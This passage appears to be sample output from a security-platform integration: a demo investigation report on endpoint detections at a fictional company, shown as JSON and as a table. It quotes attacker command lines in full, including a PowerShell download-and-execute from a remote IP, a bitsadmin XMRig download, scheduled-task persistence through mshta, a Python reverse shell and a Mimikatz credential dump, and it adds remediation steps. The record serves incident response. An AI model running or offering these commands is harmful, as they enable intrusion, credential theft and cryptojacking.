WebClient download from 20[.]42[.]96[.]49. (duplicate record)\n\n2026-01-07T19:00:00.160848Z On pcmx0024, mshta.exe executed inline VBScript to CreateObject(Wscript.Shell) and run user xmrig.exe with pool monerohash[.]com:2222.\n\n2026-01-09T14:02:31.783000Z On SCI\\SRO-KI02, cmd launched bitsadmin to download xmrig.exe from hxxp://threatactor[.]io:443/xmrig.exe to C:\\Users\\takahashi.hiroki\\xmrig.exe.\n\n2026-01-09T14:03:18.025000Z On SCI\\SRO-KI02, cmd created a scheduled task “MSOFFICEER” to run mshta vbscript that launches xmrig.exe pointing to monerohash[.]com:2222 daily at 19:00.\n\n2026-01-09T19:00:00.264224Z On pcmx0024, mshta.exe again executed inline VBScript to run user xmrig.exe with the same mining parameters.\n\n2026-01-19T10:51:55.855781Z On PCNLMBA-HR (macOS), python3 executed an inline script to establish a reverse bash shell via localhost:9001, with stdio redirection and pty.spawn('/bin/bash').\n\n2026-01-20T03:00:01.369302Z On PCDE0604, sc.exe invoked to stop the Windows Update service (wuauserv) from C:\\Bin\\Discover.cmd.\n\n2026-01-20T03:01:02.365639Z On PCDE0604, netstat -anop tcp executed from C:\\Bin\\Discover.cmd.\n\n2026-01-20T03:01:02.701016Z On PCDE0604, hostname executed from C:\\Bin\\Discover.cmd.\n\n2026-01-20T03:01:03.349585Z On PCDE0604, net config workstation executed from C:\\Bin\\Discover.cmd.\n\n2026-01-28T12:33:57.585518Z On sro-ki04, mimikatz.exe executed via PowerShell script C:\\Users\\tom.wall\\Documents\\mim\\mimi.ps1 with \"privilege::debug sekurlsa::logonpasswords exit\".\n\n2026-01-28T19:00:00.314073Z On pcmx0024, mshta.exe executed inline VBScript to run user xmrig.exe with monerohash[.]com:2222.\n\n2026-02-01T12:33:57.538271Z On sro-ki04.sci.local, mimikatz.exe executed via PowerShell with the same command line.\n\n2026-02-01T19:00:00.513019Z On pcmx0024, mshta.exe executed inline VBScript to run user xmrig.exe with monerohash[.]com:2222.\n\n2026-02-03T12:33:57.743120Z On sro-ki04, mimikatz.exe executed via PowerShell with the same command line.\n\n2026-02-05T12:33:58.183690Z On sro-ki04, mimikatz.exe executed via PowerShell with the same command line.\n\n### Technical Indicators\n\n| Type | Value | Observed On | First Seen (UTC) | Command Line / Notes |\n|---|---|---|---|---|\n| Host | pcmx0024 | mshta/XMRig runs | 2026-01-07T19:00:00.160848Z | `C:\\Windows\\system32\\mshta.EXE \"vbscript:CreateObject(Wscript.Shell).(C:\\Users\\francisco.esquivel\\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQ... -p x -k,0,true)(window.clos\"` |\n| Host | SCI\\SRO-KI02 | bitsadmin download | 2026-01-09T14:02:31.783000Z | `bitsadmin /transfer XMRig hxxp://threatactor[.]io:443/xmrig.exe \"C:\\Users\\takahashi.hiroki\\xmrig.exe\"` |\n| Task | MSOFFICEER | SCI\\SRO-KI02 | 2026-01-09T14:03:18.025000Z | `schtasks /create /sc daily /st 19:00 /tn \"MSOFFICEER\" /tr \"mshta vbscript:CreateObject(\\\"Wscript.Shell\\\").(\\\"C:\\Users\\takahashi.hiroki\\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQ... -p x -k\\\",0,true)(window.close)\" /F` |\n| Domain | monerohash[.]com:2222 | Used by XMRig | 2026-01-07T19:00:00.160848Z | Referenced in mshta/XMRig command lines |\n| URL | hxxp://threatactor[.]io:443/xmrig.exe | Payload source | 2026-01-09T14:02:31.783000Z | XMRig download via bitsadmin |\n| IP | 20[.]42[.]96[.]49:80 | Remote script | 2024-08-05T13:34:59.476000Z | `powershell -ep bypass -enc ... IEX ((New-Object Net.WebClient).DownloadString('hxxp://20[.]42[.]96[.]49:80/psrun2.txt'))` |\n| User | SCI\\francisco.esquivel | pcmx0024 | 2026-01-07T19:00:00.160848Z | Executed mshta inline VBScript launching XMRig |\n| User | SCI\\takahashi.hiroki | SCI\\SRO-KI02 | 2026-01-09T14:02:31.783000Z | Initiated bitsadmin and scheduled task for XMRig |\n| User | amanda.walters | PCUS0201 | 2024-08-05T13:34:59.476000Z | PowerShell WebClient download and invoke |\n| User | root (macOS) | PCNLMBA-HR | 2026-01-19T10:51:55.855781Z | Python reverse shell attempt to localhost:9001 |\n| File | C:\\Users\\tom.wall\\Documents\\mim\\mimi\\mimikatz.exe | sro-ki04 | 2026-01-28T12:33:57.585518Z | `\"mimikatz.exe\" privilege::debug sekurlsa::logonpasswords exit` |\n| Script | C:\\Bin\\Discover.cmd | PCDE0604 | 2026-01-20T03:00:01.369302Z | Parent of sc/systeminfo/netstat/hostname/net commands |\n\nCommands (<=300 chars):\n- `C:\\Windows\\system32\\mshta.EXE \"vbscript:CreateObject(Wscript.Shell).(C:\\Users\\francisco.esquivel\\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQVYo... -p x -k,0,true)(window.clos\"`\n- `bitsadmin /transfer XMRig hxxp://threatactor[.]io:443/xmrig.exe \"C:\\Users\\takahashi.hiroki\\xmrig.exe\"`\n- `schtasks /create /sc daily /st 19:00 /tn \"MSOFFICEER\" /tr \"mshta vbscript:CreateObject(\\\"Wscript.Shell\\\").(\\\"C:\\Users\\takahashi.hiroki\\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQ... -p x -k\\\",0,true)(window.close)\" /F`\n- `\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" -ep bypass -enc IEX ((New-Object Net.WebClient).DownloadString('hxxp://20[.]42[.]96[.]49:80/psrun2.txt'))`\n- `python3 -c import socket,os,pty,sys,signal; sock=socket.socket(); sock.connect(('localhost',9001)); [os.dup2(sock.fileno(),i) for i in range(3)]; pty.spawn('/bin/bash')` (truncated)\n\n### Process Tree\n\n- PCUS0201\n```\nC:\\Windows\\Explorer.EXE\n└─ \"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" -ep bypass -enc IEX ((New-Object Net.WebClient).DownloadString('hxxp://20[.]42[.]96[.]49:80/psrun2.txt'))\n```\n\n- SCI\\SRO-KI02\n```\ncmd.exe /c bitsadmin /transfer XMRig hxxp://threatactor[.]io:443/xmrig.exe \"C:\\Users\\takahashi.hiroki\\xmrig.exe\"\ncmd.exe /c schtasks /create /sc daily /st 19:00 /tn \"MSOFFICEER\" /tr \"mshta vbscript:CreateObject(\\\"Wscript.Shell\\\").(\\\"C:\\Users\\takahashi.hiroki\\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQ... -p x -k\\\",0,true)(window.close)\" /F\n```\n\n- pcmx0024\n```\nsvchost.exe\n└─ C:\\Windows\\system32\\mshta.EXE \"vbscript:CreateObject(Wscript.Shell).(C:\\Users\\francisco.esquivel\\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQ... -p x -k,0,true)(window.clos\"\n```\n\n- sro-ki04 / sro-ki04.sci.local\n```\n\"powershell.EXE\" -ExecutionPolicy unrestricted -File C:\\Users\\tom.wall\\Documents\\mim\\mimi.ps1\n└─ \"mimikatz.exe\" privilege::debug sekurlsa::logonpasswords exit\n```\n\n- PCNLMBA-HR (macOS)\n```\n/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal\n└─ /bin/bash\n   └─ python3 -c [reverse shell to localhost:9001 ...]  (large inline script)\n```\n\n---\n\n## Remediations and Mitigations\n- Confirm with appropriate stakeholders whether any of this activity (e.g., use of XMRig, Mimikatz tests, reverse shell testing, discovery script C:\\Bin\\Discover.cmd) was authorized.\n\nIf confirmed as a security incident, take the following actions:\n- Containment and eradication:\n  - Isolate affected hosts: pcmx0024, SCI\\SRO-KI02, PCUS0201, PCDE0604, PCNLMBA-HR, and sro-ki04 to prevent further execution and lateral movement.\n  - Remove unauthorized binaries and artifacts:\n    - Delete `C:\\Users\\takahashi.hiroki\\xmrig.exe` and any other copies of xmrig.exe under user profiles referenced.\n    - Delete `C:\\Users\\tom.wall\\Documents\\mim\\mimi\\mimikatz.exe` and the script `C:\\Users\\tom.wall\\Documents\\mim\\mimi.ps1` if not approved.\n  - Remove persistence:\n    - Delete the scheduled task named “MSOFFICEER”.\n  - Block outbound communication to known artifacts:\n    - Block monerohash[.]com:2222 egress from the environment.\n    - Block egress to 20[.]42[.]96[.]49:80 and threatactor[.]io:443 at network controls.\n- Credential hygiene:\n  - Reset passwords and revoke sessions for accounts observed in the activity (SCI\\francisco.esquivel, SCI\\takahashi.hiroki, amanda.walters, tom.wall) and enforce new credentials.\n  - Invalidate any cached credentials/tokens on sro-ki04 due to Mimikatz execution; consider LSASS memory exposure.\n- PowerShell execution policy and script control:\n  - Enforce constrained language mode and restrict PowerShell script execution to signed scripts only across Windows endpoints (mitigates abuse of PowerShell for remote downloads and tool execution).\n- Hardening native tool abuse:\n  - Disable or restrict mshta.exe execution where not required (application control rules), reducing the ability to execute inline VBScript payloads.\n  - Remove or restrict legacy utilities such as bitsadmin where not required.\n- System integrity (macOS):\n  - On PCNLMBA-HR, remove any unauthorized Python scripts in temp paths and validate launch agents/daemons for persistence; ensure root-level shells are not being invoked by unauthorized processes.\n\nPreventive mitigations (mapping to common guidance):\n- Implement application allowlisting to prevent execution of unauthorized binaries like xmrig.exe and credential access tools (e.g., prevent execution from user profile paths).\n- Enforce least-privilege for users; avoid running high-risk scripts with elevated privileges.\n- Configure network egress filtering to disallow direct outbound to mining pools and untrusted IPs/domains.\n- Apply script control policies to disallow mshta.exe and restrict WSH usage where not operationally required.\n- Ensure endpoint protection is configured to detect and block credential dumping behavior and LSASS access attempts.\n\nEntity-specific actions:\n- pcmx0024: Remove xmrig.exe under SCI\\francisco.esquivel’s profile; verify no residual scheduled tasks or startup items invoke mshta for mining.\n- SCI\\SRO-KI02: Remove `C:\\Users\\takahashi.hiroki\\xmrig.exe`; delete scheduled task “MSOFFICEER”.\n- PCUS0201: Investigate and remove any artifacts retrieved from hxxp://20[.]42[.]96[.]49:80/psrun2.txt; restrict PowerShell -EncodedCommand and -ExecutionPolicy bypass usage.\n- sro-ki04: Remove `mimikatz.exe` and the invoking script; perform credential resets and a focused compromise assessment for lateral movement artifacts.\n- PCNLMBA-HR: Remove the reverse shell Python script; audit launch agents and temporary directories; ensure root access usage is compliant.\n- PCDE0604: Validate business justification for C:\\Bin\\Discover.cmd; if unauthorized, remove or secure the script and review recent outputs/changes (e.g., service changes from sc).\n\n---\n\n## References\n- MITRE ATT&CK T1218.005: Mshta - Binaries, Proxy Execution. Abuse of mshta.exe to execute scripts and payloads.\n  https://attack.mitre.org/techniques/T1218/005/\n- MITRE ATT&CK T1059.001: Command and Scripting Interpreter: PowerShell - Using PowerShell to download and execute remote code.\n  https://attack.mitre.org/techniques/T1059/001/\n- MITRE ATT&CK T1053.005: Scheduled Task/Job: Scheduled Task - Creating scheduled tasks for persistence.\n  https://attack.mitre.org/techniques/T1053/005/\n- MITRE ATT&CK T1003: OS Credential Dumping - Use of tools like Mimikatz to access credentials.\n  https://attack.mitre.org/techniques/T1003/\n- MITRE ATT&CK T1059.006: Command and Scripting Interpreter: Python - Use of Python to execute shell/reverse shell code on macOS/Linux.\n  https://attack.mitre.org/techniques/T1059/006/\n- MITRE ATT&CK T1082: System Information Discovery - Use of native commands to enumerate system info.\n  https://attack.mitre.org/techniques/T1082/\n- MITRE ATT&CK T1049: System Network Connections Discovery - netstat and related commands to discover network connections.\n  https://attack.mitre.org/techniques/T1049/",
            "priority": 2,
            "processingStatus": {
                "__typename": "InvestigationProcessingStatus",
                "alerts": "SUCCESS",
                "assets": "SUCCESS",
                "events": "SUCCESS"
            },
            "riskScore": 9.6,
            "ruleId": null,
            "serviceDeskId": "133",
            "serviceDeskType": "Cortex XSOAR",
            "shortId": "INV01383",
            "status": "ACTIVE",
            "tags": null,
            "tenant": {
                "__typename": "TenantV4",
                "id": "96072",
                "name": "[TCU] Smiths Cogwheels Inc.",
                "subscriptions": {
                    "__typename": "TenantSubscriptions",
                    "granted": [
                        {
                            "__typename": "TenantSubscription",
                            "serviceName": "Network Detection and Response"
                        },
                        {
                            "__typename": "TenantSubscription",
                            "serviceName": "Access Point"
                        },
                        {
                            "__typename": "TenantSubscription",
                            "serviceName": "PROVISIONING - MDR"
                        },
                        {
                            "__typename": "TenantSubscription",
                            "serviceName": "Taegis Native Agent"
                        },
                        {
                            "__typename": "TenantSubscription",
                            "serviceName": "PROVISIONING - MXDR Plus"
                        },
                        {
                            "__typename": "TenantSubscription",
                            "serviceName": "XDR Demo"
                        },
                        {
                            "__typename": "TenantSubscription",
                            "serviceName": "MXDR OT"
                        },
                        {
                            "__typename": "TenantSubscription",
                            "serviceName": "Identity Detection and Response"
                        },
                        {
                            "__typename": "TenantSubscription",
                            "serviceName": "Unlimited Response"
                        }
                    ]
                }
            },
            "tenantId": "96072",
            "tenant_id": "96072",
            "title": "2026-04-13 - [Demo] Multi-vendor endpoint detections",
            "type": "SECURITY_INVESTIGATION",
            "updatedAt": "2026-12-15T23:50:34.066321Z",
            "updatedById": "EXAMPLE0CLIENT0ID0000000000000000@clients",
            "updatedBySubject": {
                "__typename": "Subject",
                "displayName": "POV_STUDIO",
                "id": "EXAMPLE0CLIENT0ID0000000000000000@clients",
                "identity": {
                    "__typename": "Client",
                    "clientID": "WcmjPzfYoXFe9Ms8Bs9F1RGYlJzlnYIP",
                    "environment": "production",
                    "id": "WcmjPzfYoXFe9Ms8Bs9F1RGYlJzlnYIP",
                    "name": "POV_STUDIO",
                    "tenantID": "96072"
                },
                "name": "POV_STUDIO"
            },
            "url": "https://ctpx.secureworks.com/investigations/c4d2df05-6707-46e9-b45d-3b7118992097"
        }
    }
}
```

#### Human Readable Output

>### Taegis Investigations
>
>|__typename|alertsEvidenceCount|assignee|assigneeId|assigneeSubject|commentsCount|contributorIds|contributorSubjects|createdAt|createdById|createdBySubject|created_at|created_by|id|isCreatedByPartner|keyFindings|key_findings|priority|processingStatus|riskScore|serviceDeskId|serviceDeskType|shortId|status|tenant|tenantId|tenant_id|title|type|updatedAt|updatedById|updatedBySubject|url|
>|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|
>| InvestigationV2 | 16 | id: 3c6d1e8e-67b7-45e7-a430-274c535196cf<br/>name: Frank Dietrich l Smiths Cogwheels<br/>given_name: Frank<br/>family_name: Dietrich l Smiths Cogwheels<br/>email: user1@example.com | 3c6d1e8e-67b7-45e7-a430-274c535196cf | id: 3c6d1e8e-67b7-45e7-a430-274c535196cf<br/>name: user1@example.com<br/>displayName: Frank Dietrich l Smiths Cogwheels<br/>identity: {"id": "3c6d1e8e-67b7-45e7-a430-274c535196cf", "masked": false, "given_name": "Frank", "family_name": "Dietrich l Smiths Cogwheels", "email": "user1@example.com", "status": "Registered", "__typename": "TDRUser", "tenant_status": "Registered", "phone_number": null, "phone_extension": "", "secondary_phone_number": "", "secondary_phone_extension": ""}<br/>__typename: Subject | total: 2<br/>unread: 1<br/>__typename: InvestigationCommentsCount | EXAMPLE0CLIENT0ID0000000000000000@clients,<br/>EXAMPLE0CLIENT0ID0000000000000000@clients,<br/>3c6d1e8e-67b7-45e7-a430-274c535196cf,<br/>8dbdb739-c754-45b3-a5db-29552a122db9,<br/>EXAMPLE0CLIENT0ID0000000000000000@clients,<br/>EXAMPLE0CLIENT0ID0000000000000000@clients,<br/>5405 | {'id': 'EXAMPLE0CLIENT0ID0000000000000000@clients', 'name': 'POV_STUDIO', 'displayName': 'POV_STUDIO', 'identity': {'id': 'WcmjPzfYoXFe9Ms8Bs9F1RGYlJzlnYIP', 'name': 'POV_STUDIO', 'clientID': 'WcmjPzfYoXFe9Ms8Bs9F1RGYlJzlnYIP', 'tenantID': '96072', 'environment': 'production', '__typename': 'Client'}, '__typename': 'Subject'},<br/>{'id': 'EXAMPLE0CLIENT0ID0000000000000000@clients', 'name': 'alert-prioritizer-prod', 'displayName': 'alert-prioritizer-prod', 'identity': None, '__typename': 'Subject'},<br/>{'id': '3c6d1e8e-67b7-45e7-a430-274c535196cf', 'name': 'user1@example.com', 'displayName': 'Frank Dietrich l Smiths Cogwheels', 'identity': {'id': '3c6d1e8e-67b7-45e7-a430-274c535196cf', 'masked': False, 'given_name': 'Frank', 'family_name': 'Dietrich l Smiths Cogwheels', 'email': 'user1@example.com', 'status': 'Registered', '__typename': 'TDRUser'}, '__typename': 'Subject'},<br/>{'id': '8dbdb739-c754-45b3-a5db-29552a122db9', 'name': 'user3@example.com', 'displayName': 'Example User1', 'identity': {'id': '8dbdb739-c754-45b3-a5db-29552a122db9', 'masked': False, 'given_name': 'Example User3', 'family_name': 'Example User2', 'email': 'user2@example.com', 'status': 'Registered', '__typename': 'TDRUser'}, '__typename': 'Subject'},<br/>{'id': 'EXAMPLE0CLIENT0ID0000000000000000@clients', 'name': 'Automation (5000)', 'displayName': 'Automation (5000)', 'identity': None, '__typename': 'Subject'},<br/>{'id': 'EXAMPLE0CLIENT0ID0000000000000000@clients', 'name': 'Automation (96072)', 'displayName': 'Automation (96072)', 'identity': {'id': '9ZCttsGdF30OY3bFNPZnQpn0JHLeUHSh', 'name': 'Automation (96072)', 'clientID': '9ZCttsGdF30OY3bFNPZnQpn0JHLeUHSh', 'tenantID': '96072', 'environment': 'production', '__typename': 'Client'}, '__typename': 'Subject'},<br/>{'id': '5405', 'name': 'Sophos', 'displayName': 'Sophos', 'identity': {'id': '5405', 'masked': True, 'given_name': 'Sophos', 'family_name': 'Sophos', 'email': 'Sophos', 'status': '', '__typename': 'TDRUser'}, '__typename': 'Subject'} | 2026-04-13T11:00:13.96763Z | 8dbdb739-c754-45b3-a5db-29552a122db9 | id: 8dbdb739-c754-45b3-a5db-29552a122db9<br/>name: user3@example.com<br/>displayName: Example User1<br/>identity: {"id": "8dbdb739-c754-45b3-a5db-29552a122db9", "masked": false, "given_name": "Example User3", "family_name": "Example User2", "email": "user2@example.com", "status": "Registered", "__typename": "TDRUser"}<br/>__typename: Subject | 2026-04-13T11:00:13.96763Z | Example User1 | c4d2df05-6707-46e9-b45d-3b7118992097 | true | ## Incident Summary:<br/>Between 2024-08-05 and 2026-02-05 (UTC), multiple hosts across the environment executed suspicious command lines indicative of unauthorized payload retrieval, persistence, credential access tooling, crypto-mining activity, and a reverse shell attempt. Affected assets include Windows hosts pcmx0024, SCI\SRO-KI02, PCUS0201, PCDE0604, sro-ki04 (sro-ki04.sci.local), and macOS host PCNLMBA-HR. Notable suspicious entities observed were command usage of mshta.exe to spawn XMRig with pool monerohash[.]com:2222, PowerShell downloading and invoking a remote script from 20[.]42[.]96[.]49, scheduled task “MSOFFICEER” configured to run mshta to launch XMRig daily, Mimikatz executions from C:\Users\tom.wall\Documents\mim\mimi\mimikatz.exe, a Python reverse shell attempt to localhost:9001, and discovery commands sourced from C:\Bin\Discover.cmd. The potential impact includes unauthorized resource consumption (mining), credential exposure, remote code execution, and post-compromise discovery. Based on the data, the root cause appears to be multiple unauthorized tool executions introduced via native utilities (bitsadmin, mshta, PowerShell) and local scripts.<br/><br/>---<br/><br/>## Incident Details<br/><br/>pcmx0024<br/>On this workstation, mshta.exe executed inline VBScript that created a WScript.Shell object to run a user-directory XMRig binary with parameters pointing to monerohash[.]com:2222 and a long wallet/user string. These executions occurred repeatedly at 19:00 UTC on different dates. The mshta command line directly references the intended XMRig binary under the user profile for SCI\francisco.esquivel, and the syntax indicates mshta was used to launch the miner and then close the window.<br/><br/>SCI\SRO-KI02<br/>On this host, cmd initiated bitsadmin to download a file named xmrig.exe from hxxp://threatactor[.]io:443/xmrig.exe into the user profile for SCI\takahashi.hiroki. Immediately after, cmd created a scheduled task named “MSOFFICEER” set for 19:00 daily that executes an mshta inline VBScript to CreateObject("Wscript.Shell") and run the same xmrig.exe with pool monerohash[.]com:2222 and arguments, then close the window. This sequence indicates payload retrieval followed by persistence to re-launch the miner at a fixed time.<br/><br/>PCUS0201<br/>PowerShell executed with ExecutionPolicy bypass and an encoded command that decodes to IEX ((New-Object Net.WebClient).DownloadString('hxxp://20[.]42[.]96[.]49:80/psrun2.txt')). Multiple process records show the same event with the same decoded command, indicating the host attempted to download and invoke a remote script from an IP address.<br/><br/>PCNLMBA-HR (macOS)<br/>A python3 process was executed (as root) via bash from Terminal, supplying a large inline Python script that attempts to connect back to localhost on port 9001, redirect standard file descriptors to the socket, spawn /bin/bash via pty, and handle timeouts. This is consistent with a reverse shell testing or attempt to establish an interactive shell.<br/><br/>PCDE0604<br/>A series of discovery-related commands were run in close succession, all spawned by cmd.exe executing C:\Bin\Discover.cmd. Commands included stopping the Windows Update service (sc stop wuauserv), systeminfo, netstat -anop tcp, hostname, and net config workstation. The parent command line shows these were orchestrated by a script at C:\Bin\Discover.cmd.<br/><br/>sro-ki04 / sro-ki04.sci.local<br/>Over multiple dates, PowerShell ran with -ExecutionPolicy unrestricted and a script at C:\Users\tom.wall\Documents\mim\mimi.ps1, which then executed mimikatz.exe with the command line "privilege::debug sekurlsa::logonpasswords exit". Evidence shows occurrences on 2026-01-28, 2026-01-30, 2026-02-01, 2026-02-03, and 2026-02-05 (UTC). Related alert records also tied activity to LSASS process context as part of the alert evidence. The mimikatz binary resided in the user’s Documents path.<br/><br/>### Timeline<br/>2024-08-05T13:34:59.476000Z PowerShell on PCUS0201 executed an encoded command that decodes to download and invoke a script from hxxp://20[.]42[.]96[.]49:80/psrun2.txt.<br/><br/>2024-08-05T13:34:59.476000Z PowerShell on PCUS0201 executed the same encoded download-and-execute command from hxxp://20[.]42[.]96[.]49:80/psrun2.txt. (duplicate record)<br/><br/>2024-08-05T13:34:59.476000Z PowerShell on PCUS0201 executed an encoded command consistent with a WebClient download from 20[.]42[.]96[.]49.<br/><br/>2024-08-05T13:34:59.476000Z PowerShell on PCUS0201 executed an encoded command consistent with a WebClient download from 20[.]42[.]96[.]49. (duplicate record)<br/><br/>2026-01-07T19:00:00.160848Z On pcmx0024, mshta.exe executed inline VBScript to CreateObject(Wscript.Shell) and run user xmrig.exe with pool monerohash[.]com:2222.<br/><br/>2026-01-09T14:02:31.783000Z On SCI\SRO-KI02, cmd launched bitsadmin to download xmrig.exe from hxxp://threatactor[.]io:443/xmrig.exe to C:\Users\takahashi.hiroki\xmrig.exe.<br/><br/>2026-01-09T14:03:18.025000Z On SCI\SRO-KI02, cmd created a scheduled task “MSOFFICEER” to run mshta vbscript that launches xmrig.exe pointing to monerohash[.]com:2222 daily at 19:00.<br/><br/>2026-01-09T19:00:00.264224Z On pcmx0024, mshta.exe again executed inline VBScript to run user xmrig.exe with the same mining parameters.<br/><br/>2026-01-19T10:51:55.855781Z On PCNLMBA-HR (macOS), python3 executed an inline script to establish a reverse bash shell via localhost:9001, with stdio redirection and pty.spawn('/bin/bash').<br/><br/>2026-01-20T03:00:01.369302Z On PCDE0604, sc.exe invoked to stop the Windows Update service (wuauserv) from C:\Bin\Discover.cmd.<br/><br/>2026-01-20T03:01:02.365639Z On PCDE0604, netstat -anop tcp executed from C:\Bin\Discover.cmd.<br/><br/>2026-01-20T03:01:02.701016Z On PCDE0604, hostname executed from C:\Bin\Discover.cmd.<br/><br/>2026-01-20T03:01:03.349585Z On PCDE0604, net config workstation executed from C:\Bin\Discover.cmd.<br/><br/>2026-01-28T12:33:57.585518Z On sro-ki04, mimikatz.exe executed via PowerShell script C:\Users\tom.wall\Documents\mim\mimi.ps1 with "privilege::debug sekurlsa::logonpasswords exit".<br/><br/>2026-01-28T19:00:00.314073Z On pcmx0024, mshta.exe executed inline VBScript to run user xmrig.exe with monerohash[.]com:2222.<br/><br/>2026-02-01T12:33:57.538271Z On sro-ki04.sci.local, mimikatz.exe executed via PowerShell with the same command line.<br/><br/>2026-02-01T19:00:00.513019Z On pcmx0024, mshta.exe executed inline VBScript to run user xmrig.exe with monerohash[.]com:2222.<br/><br/>2026-02-03T12:33:57.743120Z On sro-ki04, mimikatz.exe executed via PowerShell with the same command line.<br/><br/>2026-02-05T12:33:58.183690Z On sro-ki04, mimikatz.exe executed via PowerShell with the same command line.<br/><br/>### Technical Indicators<br/><br/>\| Type \| Value \| Observed On \| First Seen (UTC) \| Command Line / Notes \|<br/>\|---\|---\|---\|---\|---\|<br/>\| Host \| pcmx0024 \| mshta/XMRig runs \| 2026-01-07T19:00:00.160848Z \| \`C:\Windows\system32\mshta.EXE "vbscript:CreateObject(Wscript.Shell).(C:\Users\francisco.esquivel\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQ... -p x -k,0,true)(window.clos"\` \|<br/>\| Host \| SCI\SRO-KI02 \| bitsadmin download \| 2026-01-09T14:02:31.783000Z \| \`bitsadmin /transfer XMRig hxxp://threatactor[.]io:443/xmrig.exe "C:\Users\takahashi.hiroki\xmrig.exe"\` \|<br/>\| Task \| MSOFFICEER \| SCI\SRO-KI02 \| 2026-01-09T14:03:18.025000Z \| \`schtasks /create /sc daily /st 19:00 /tn "MSOFFICEER" /tr "mshta vbscript:CreateObject(\"Wscript.Shell\").(\"C:\Users\takahashi.hiroki\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQ... -p x -k\",0,true)(window.close)" /F\` \|<br/>\| Domain \| monerohash[.]com:2222 \| Used by XMRig \| 2026-01-07T19:00:00.160848Z \| Referenced in mshta/XMRig command lines \|<br/>\| URL \| hxxp://threatactor[.]io:443/xmrig.exe \| Payload source \| 2026-01-09T14:02:31.783000Z \| XMRig download via bitsadmin \|<br/>\| IP \| 20[.]42[.]96[.]49:80 \| Remote script \| 2024-08-05T13:34:59.476000Z \| \`powershell -ep bypass -enc ... IEX ((New-Object Net.WebClient).DownloadString('hxxp://20[.]42[.]96[.]49:80/psrun2.txt'))\` \|<br/>\| User \| SCI\francisco.esquivel \| pcmx0024 \| 2026-01-07T19:00:00.160848Z \| Executed mshta inline VBScript launching XMRig \|<br/>\| User \| SCI\takahashi.hiroki \| SCI\SRO-KI02 \| 2026-01-09T14:02:31.783000Z \| Initiated bitsadmin and scheduled task for XMRig \|<br/>\| User \| amanda.walters \| PCUS0201 \| 2024-08-05T13:34:59.476000Z \| PowerShell WebClient download and invoke \|<br/>\| User \| root (macOS) \| PCNLMBA-HR \| 2026-01-19T10:51:55.855781Z \| Python reverse shell attempt to localhost:9001 \|<br/>\| File \| C:\Users\tom.wall\Documents\mim\mimi\mimikatz.exe \| sro-ki04 \| 2026-01-28T12:33:57.585518Z \| \`"mimikatz.exe" privilege::debug sekurlsa::logonpasswords exit\` \|<br/>\| Script \| C:\Bin\Discover.cmd \| PCDE0604 \| 2026-01-20T03:00:01.369302Z \| Parent of sc/systeminfo/netstat/hostname/net commands \|<br/><br/>Commands (<=300 chars):<br/>- \`C:\Windows\system32\mshta.EXE "vbscript:CreateObject(Wscript.Shell).(C:\Users\francisco.esquivel\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQVYo... -p x -k,0,true)(window.clos"\`<br/>- \`bitsadmin /transfer XMRig hxxp://threatactor[.]io:443/xmrig.exe "C:\Users\takahashi.hiroki\xmrig.exe"\`<br/>- \`schtasks /create /sc daily /st 19:00 /tn "MSOFFICEER" /tr "mshta vbscript:CreateObject(\"Wscript.Shell\").(\"C:\Users\takahashi.hiroki\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQ... -p x -k\",0,true)(window.close)" /F\`<br/>- \`"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -ep bypass -enc IEX ((New-Object Net.WebClient).DownloadString('hxxp://20[.]42[.]96[.]49:80/psrun2.txt'))\`<br/>- \`python3 -c import socket,os,pty,sys,signal; sock=socket.socket(); sock.connect(('localhost',9001)); [os.dup2(sock.fileno(),i) for i in range(3)]; pty.spawn('/bin/bash')\` (truncated)<br/><br/>### Process Tree<br/><br/>- PCUS0201<br/>\`\`\`<br/>C:\Windows\Explorer.EXE<br/>└─ "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -ep bypass -enc IEX ((New-Object Net.WebClient).DownloadString('hxxp://20[.]42[.]96[.]49:80/psrun2.txt'))<br/>\`\`\`<br/><br/>- SCI\SRO-KI02<br/>\`\`\`<br/>cmd.exe /c bitsadmin /transfer XMRig hxxp://threatactor[.]io:443/xmrig.exe "C:\Users\takahashi.hiroki\xmrig.exe"<br/>cmd.exe /c schtasks /create /sc daily /st 19:00 /tn "MSOFFICEER" /tr "mshta vbscript:CreateObject(\"Wscript.Shell\").(\"C:\Users\takahashi.hiroki\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQ... -p x -k\",0,true)(window.close)" /F<br/>\`\`\`<br/><br/>- pcmx0024<br/>\`\`\`<br/>svchost.exe<br/>└─ C:\Windows\system32\mshta.EXE "vbscript:CreateObject(Wscript.Shell).(C:\Users\francisco.esquivel\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQ... -p x -k,0,true)(window.clos"<br/>\`\`\`<br/><br/>- sro-ki04 / sro-ki04.sci.local<br/>\`\`\`<br/>"powershell.EXE" -ExecutionPolicy unrestricted -File C:\Users\tom.wall\Documents\mim\mimi.ps1<br/>└─ "mimikatz.exe" privilege::debug sekurlsa::logonpasswords exit<br/>\`\`\`<br/><br/>- PCNLMBA-HR (macOS)<br/>\`\`\`<br/>/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal<br/>└─ /bin/bash<br/>   └─ python3 -c [reverse shell to localhost:9001 ...]  (large inline script)<br/>\`\`\`<br/><br/>---<br/><br/>## Remediations and Mitigations<br/>- Confirm with appropriate stakeholders whether any of this activity (e.g., use of XMRig, Mimikatz tests, reverse shell testing, discovery script C:\Bin\Discover.cmd) was authorized.<br/><br/>If confirmed as a security incident, take the following actions:<br/>- Containment and eradication:<br/>  - Isolate affected 